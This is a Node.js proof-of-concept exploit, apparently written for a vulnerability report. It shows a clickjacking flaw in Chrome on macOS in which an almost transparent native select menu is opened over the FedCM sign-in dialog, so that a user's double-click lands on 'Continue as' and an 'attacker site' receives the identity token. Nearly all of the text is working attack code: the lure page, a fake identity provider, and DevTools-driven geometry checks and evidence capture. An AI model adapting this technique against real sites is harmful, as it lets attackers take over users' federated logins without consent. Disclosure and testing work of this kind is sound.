// Chrome macOS: native <select> menu hides the FedCM dialog, second click of a double-click may land on "Continue as".
// Run:  node fedcm-poc.mjs          (fake IdP + fake account, localhost only, temporary Chrome profile)
// Tested: Chrome 159.0.8154.113, macOS 27.3.1, no feature flags.
import {spawn, execFileSync} from 'child_process'; import http from 'http'; import fs from 'fs'; import os from 'os';
const [,, mode, WINS] = process.argv, I = 'http://localhost:18490', A = 'http://127.0.0.1:18490', z = t => new Promise(r => setTimeout(r, t));
const page = `<!doctype html><meta charset=utf-8><title>attacker site</title><style>body{font:18px system-ui;margin:0}
#b{position:fixed;right:10px;top:135px;width:380px;height:44px;font-size:22px}select{position:fixed;right:0;top:0;width:425px;height:40px;opacity:.01;font-size:32px}#o{padding:60px 20px;white-space:pre-wrap;width:50vw}</style>
<select id=s></select><button id=b>1. Click here</button><div id=o></div><script>
const t0 = performance.now(), ev = window.events = [], L = x => { ev.push(Math.round(performance.now() - t0) + ' ms  ' + x); o.textContent = ev.join('\\n'); fetch('/log?' + encodeURIComponent(ev.at(-1))); };
const sp = n => '\\u00a0'.repeat(n);
for (let i = 0; i < 9; i++) s.add(new Option(i == 3 ? sp(5) + "2. Double-click here" + sp(16) : sp(52)));
s.selectedIndex = 0; const control = /control/.test(location.search);
b.onclick = () => {
  b.remove(); L('FedCM requested');
  navigator.credentials.get({identity: {context: 'continue', providers: [{configURL: '${I}/config.json', clientId: 'lab', nonce: '1'}]}, mediation: 'required'})
    .then(c => L('TOKEN RECEIVED BY ATTACKER: ' + c.token), e => L(e.name + ' ' + e.message));
  if (!control) setTimeout(() => { try { s.showPicker(); L('menu opened over the dialog'); } catch (e) { L('showPicker ' + e.message); } }, 700);
};
s.onchange = () => L('first click hit the menu'); s.onclick = () => L('select click');
</script>`;
const h = (q, r) => {
  const u = new URL(q.url, I), p = u.pathname, j = o => { r.setHeader('Content-Type', 'application/json'); r.end(JSON.stringify(o)); };
  r.setHeader('Access-Control-Allow-Origin', q.headers.origin || '*'); r.setHeader('Access-Control-Allow-Credentials', 'true');
  if (p == '/log') { if (u.search.includes('first')) globalThis.hit = Date.now(); console.log('  page:', decodeURIComponent(u.search.slice(1))); return r.end(); }
  if (p == '/login') { r.setHeader('Set-Login', 'logged-in'); r.setHeader('Content-Type', 'text/html'); return r.end(`<title>fake IdP</title>signed in<script>navigator.login.setStatus("logged-in"); setTimeout(() => location = '${A}/' + location.search, 600)</script>`); }
  if (p == '/.well-known/web-identity') return j({provider_urls: [I + '/config.json']});
  if (p == '/config.json') return j({accounts_endpoint: '/accounts', client_metadata_endpoint: '/meta', id_assertion_endpoint: '/token', login_url: '/login'});
  if (p == '/accounts') return j({accounts: [{id: '1', name: 'Lab User', given_name: 'Lab', email: 'lab@example.test', approved_clients: []}]});
  if (p == '/meta') return j({privacy_policy_url: A + '/p', terms_of_service_url: A + '/t'});
  if (p == '/token') { console.log('  IdP: token requested ' + (Date.now() - (globalThis.hit || Date.now())) + ' ms after the menu click'); q.resume(); return q.on('end', () => j({token: 'LAB-IDENTITY-TOKEN'})); }
  r.setHeader('Content-Type', 'text/html'); r.end(page);
};
http.createServer(h).listen(18490, '127.0.0.1'); http.createServer(h).listen(18490, '::1');
const prof = fs.mkdtempSync(os.tmpdir() + '/fedcm-poc-');
const c = spawn(process.env.CHROME || '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome', ['--user-data-dir=' + prof, '--no-first-run', '--no-default-browser-check', '--use-mock-keychain', '--window-size=1200,831', ...(mode == 'check' ? ['--remote-debugging-port=0'] : []), I + '/login' + (mode == 'control' ? '?control' : '')], {stdio: ['ignore', 'ignore', 'pipe']});
const end = async () => { c.kill(); await z(1200); fs.rmSync(prof, {recursive: true, force: true}); process.exit(0); };
process.on('SIGINT', end); process.on('SIGTERM', end); if (mode != 'check') { c.on('exit', end); c.stderr.resume(); console.log('Click 1, then double-click the row. Close Chrome or press Ctrl+C to stop.'); }
else {   // geometry check without touching the real mouse
  const ws = await new Promise((r, j) => { let b = ''; c.stderr.on('data', d => { b += d; const m = b.match(/ws:\/\/\S+/); if (m) r(m[0]); }); setTimeout(() => j(Error(b)), 20000); });
  const w = new WebSocket(ws); await new Promise(r => w.onopen = r); let id = 0; const P = {}; w.onmessage = e => { const m = JSON.parse(e.data); if (m.id) P[m.id]?.(m); };
  const s = (method, params = {}, sessionId) => Promise.race([new Promise(r => { P[++id] = r; w.send(JSON.stringify({id, method, params, sessionId})); }), z(3000).then(() => ({}))]);
  await z(3000); const t = (await s('Target.getTargets')).result.targetInfos.find(t => t.url.startsWith(A)).targetId, x = (await s('Target.attachToTarget', {targetId: t, flatten: true})).result.sessionId;
  const r = JSON.parse((await s('Runtime.evaluate', {expression: 'JSON.stringify(b.getBoundingClientRect())', returnByValue: true}, x)).result.result.value);
  for (const type of ['mousePressed', 'mouseReleased']) s('Input.dispatchMouseEvent', {type, x: r.x + 100, y: r.y + 20, button: 'left', clickCount: 1}, x);
  let last = ''; const t0 = Date.now();
  while (Date.now() - t0 < 4500) { const f = execFileSync(WINS, [String(c.pid)]).toString().trim().split('\n').filter(l => l[0] == 'W').map(l => l.replace(/^W (\d+) layer (\S+) alpha (\S+) rect /, '#$1 L$2 a$3 ')).join(' | '); if (f != last) console.log(`+${((Date.now() - t0) / 1000).toFixed(1)}s`, last = f);
    if (Date.now() - t0 > 1500 && !globalThis.shot) { globalThis.shot = 1; for (const l of f.split(' | ')) if (l.includes('L101')) try { execFileSync('screencapture', ['-x', '-o', '-l', l.match(/#(\d+)/)[1], import.meta.dirname + '/evidence/poc-menu.png']); } catch {} } await z(150); }
  await end();
}
